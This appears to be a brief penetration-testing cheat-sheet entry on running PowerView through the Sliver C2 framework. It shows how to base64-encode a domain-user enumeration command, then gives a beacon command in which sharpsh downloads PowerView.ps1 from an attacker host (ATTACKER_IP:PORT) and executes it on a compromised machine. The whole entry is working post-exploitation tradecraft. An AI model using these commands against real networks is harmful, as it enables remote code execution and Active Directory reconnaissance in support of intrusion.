# PowerView

### 1) Run with Sharpsh

Convert our desired command to base64

```
echo -n "get-netuser | select  samaccountname,description" | base64 
```

Run command

```
sliver (BEACON) > sharpsh -- '-u http://ATTACKER_IP:PORT/PowerView.ps1 -e -c ENCODED_COMMAND'
```
